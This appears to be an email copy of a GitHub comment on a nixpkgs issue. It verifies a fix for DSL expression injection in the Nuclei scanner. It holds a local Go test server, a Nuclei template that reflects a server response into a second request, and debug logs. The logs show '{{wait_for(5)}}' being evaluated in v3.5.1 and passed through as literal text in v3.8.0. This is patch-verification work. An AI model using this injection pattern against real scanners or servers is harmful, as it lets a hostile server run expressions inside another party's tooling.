From: "Misaka13514" <Misaka13514@users.noreply.github.com>
To: nixpkgs@nixlore.dev
Subject: =?utf-8?q?Re:_ProjectDiscovery_Nuclei_3_before_3.8.0_allows_DSL_expressio?= =?utf-8?q?n_injection._This_=E2=80=A6?=
Date: Wed, 22 Apr 2026 16:03:39 +0000
Message-ID: <512401.c4297856492@nixpkgs.nixlore.dev>
In-Reply-To: <512401@nixpkgs.nixlore.dev>
References: <512401@nixpkgs.nixlore.dev>
List-Id: <nixpkgs.nixlore.dev>
X-GitHub-URL: https://github.com/NixOS/nixpkgs/issues/512401#issuecomment-4297856492
X-GitHub-Login: Misaka13514
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit

This should be fixed in #511099 and #512431

```sh
$ cat server.go
package main

import (
        "fmt"
        "io"
        "log"
        "net/http"
        "strings"
)

func splitArgs(value string) []string {
        var parts []string
        var current strings.Builder

        quote := rune(0)
        escaped := false
        flush := func() {
                part := strings.TrimSpace(current.String())
                if part != "" {
                        parts = append(parts, part)
                }
                current.Reset()
        }

        for _, ch := range value {
                switch {
                case escaped:
                        current.WriteRune(ch)
                        escaped = false
                case ch == '\\':
                        current.WriteRune(ch)
                        escaped = true
                case quote != 0:
                        current.WriteRune(ch)
                        if ch == quote {
                                quote = 0
                        }
                case ch == '\'' || ch == '"':
                        current.WriteRune(ch)
                        quote = ch
                case ch == ',':
                        flush()
                default:
                        current.WriteRune(ch)
                }
        }

        flush()
        return parts
}

func formatArgs(values []string) string {
        parts := make([]string, 0, len(values))
        for _, value := range values {
                parts = append(parts, splitArgs(value)...)
        }
        return strings.Join(parts, ", ")
}

func main() {
        http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
                body, err := io.ReadAll(r.Body)
                if err != nil {
                        log.Printf("method=%s path=%s query=%q body_read_error=%q", r.Method, r.URL.Path, r.URL.RawQuery, err.Error())
                        http.Error(w, http.StatusText(http.StatusBadRequest), http.StatusBadRequest)
                        return
                }
                r.Body.Close()
                log.Printf("method=%s path=%s query=%q body=%q", r.Method, r.URL.Path, r.URL.RawQuery, string(body))

                if r.Method != http.MethodGet {
                        w.WriteHeader(http.StatusNoContent)
                        return
                }

                query := r.URL.Query()
                funcName := strings.TrimSpace(query.Get("func"))
                args := formatArgs(query["args"])

                if args == "" {
                        fmt.Fprintf(w, "{{%s()}}", funcName)
                        return
                }

                fmt.Fprintf(w, "{{%s(%s)}}", funcName, args)
        })

        log.Fatal(http.ListenAndServe(":8088", nil))
}
$ nix run nixpkgs#go -- run server.go
2026/04/22 23:57:52 method=GET path=/ query="func=wait_for&args=5" body=""
2026/04/22 23:57:57 method=POST path=/reuse query="" body="data=true"
2026/04/22 23:58:42 method=GET path=/ query="func=wait_for&args=5" body=""
2026/04/22 23:58:42 method=POST path=/reuse query="" body="data={{wait_for(5)}}"
```


```sh
~ $ cat eval-while-validating.yaml
id: eval-while-validating

info:
  name: Evaluate expressions while validating
  author: dwisiswant0
  severity: info
  tags: test

http:
  - raw:
      - |
        GET /?func={{url_encode(func)}}&args={{url_encode(args)}} HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /reuse HTTP/1.1
        Host: {{Hostname}}

        data={{body_1_internal}}

    extractors:
      - type: dsl
        name: body_1_internal
        internal: true
        dsl:
          - body_1
~ $ nix shell github:NixOS/nixpkgs/release-25.11#nuclei -c time nuclei -t eval-while-validating.yaml -u "http://localhost:8088/" -var "func=wait_for" -var "args=5" -debug

                     __     _
   ____  __  _______/ /__  (_)
  / __ \/ / / / ___/ / _ \/ /
 / / / / /_/ / /__/ /  __/ /
/_/ /_/\__,_/\___/_/\___/_/   v3.5.1

                projectdiscovery.io

[INF] Current nuclei version: v3.5.1 (outdated)
[INF] Current nuclei-templates version: v10.4.2 (latest)
[WRN] Scan results upload to cloud is disabled.
[INF] New templates added in latest release: 121
[INF] Templates loaded for current scan: 1
[WRN] Loading 1 unsigned templates for scan. Use with caution.
[INF] Targets loaded for current scan: 1
[INF] [eval-while-validating] Dumped HTTP request for http://localhost:8088/?func=wait_for&args=5

GET /?func=wait_for&args=5 HTTP/1.1
Host: localhost:8088
User-Agent: Mozilla/5.0 (Macintosh; U; Intel Mac OS X 10_6_8; es-es) AppleWebKit/533.21.1 (KHTML, like Gecko) Version/5.0.5 Safari/533.21.1
Connection: close
Accept-Encoding: gzip

[DBG] [eval-while-validating] Dumped HTTP response http://localhost:8088/?func=wait_for&args=5

HTTP/1.1 200 OK
Connection: close
Content-Length: 15
Content-Type: text/plain; charset=utf-8
Date: Wed, 22 Apr 2026 15:57:52 GMT

{{wait_for(5)}}
[INF] [eval-while-validating] Dumped HTTP request for http://localhost:8088/reuse

POST /reuse HTTP/1.1
Host: localhost:8088
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.8.1 Safari/605.1.15
Connection: close
Content-Length: 9
Accept-Encoding: gzip

data=true
[DBG] [eval-while-validating] Dumped HTTP response http://localhost:8088/reuse

HTTP/1.1 204 No Content
Connection: close
Content-Length: 0
Date: Wed, 22 Apr 2026 15:57:57 GMT

[INF] Scan completed in 5.013516166s. No results found.
        6.76 real         0.09 user         0.09 sys
~ $ nix shell github:Misaka13514/nixpkgs/backport-511099-to-release-25.11#nuclei -c time nuclei -t eval-while-validating.yaml -u "http://localhost:8088/" -var "func=wait_for" -var "args=5" -debug

                     __     _
   ____  __  _______/ /__  (_)
  / __ \/ / / / ___/ / _ \/ /
 / / / / /_/ / /__/ /  __/ /
/_/ /_/\__,_/\___/_/\___/_/   v3.8.0

                projectdiscovery.io

[INF] Current nuclei version: v3.8.0 (latest)
[INF] Current nuclei-templates version: v10.4.2 (latest)
[WRN] Scan results upload to cloud is disabled.
[INF] New templates added in latest release: 121
[INF] Templates loaded for current scan: 1
[WRN] Loading 1 unsigned templates for scan. Use with caution.
[INF] Targets loaded for current scan: 1
[INF] [eval-while-validating] Dumped HTTP request for http://localhost:8088/?func=wait_for&args=5

GET /?func=wait_for&args=5 HTTP/1.1
Host: localhost:8088
User-Agent: Mozilla/5.0 (Macintosh, Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.13 Safari/605.1.15
Connection: close
Accept-Encoding: gzip

[DBG] [eval-while-validating] Dumped HTTP response http://localhost:8088/?func=wait_for&args=5

HTTP/1.1 200 OK
Connection: close
Content-Length: 15
Content-Type: text/plain; charset=utf-8
Date: Wed, 22 Apr 2026 15:58:42 GMT

{{wait_for(5)}}
[INF] [eval-while-validating] Dumped HTTP request for http://localhost:8088/reuse

POST /reuse HTTP/1.1
Host: localhost:8088
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1
Connection: close
Content-Length: 20
Accept-Encoding: gzip

data={{wait_for(5)}}
[DBG] [eval-while-validating] Dumped HTTP response http://localhost:8088/reuse

HTTP/1.1 204 No Content
Connection: close
Content-Length: 0
Date: Wed, 22 Apr 2026 15:58:42 GMT

[INF] Scan completed in 5.07475ms. No results found.
        1.61 real         0.11 user         0.09 sys
```
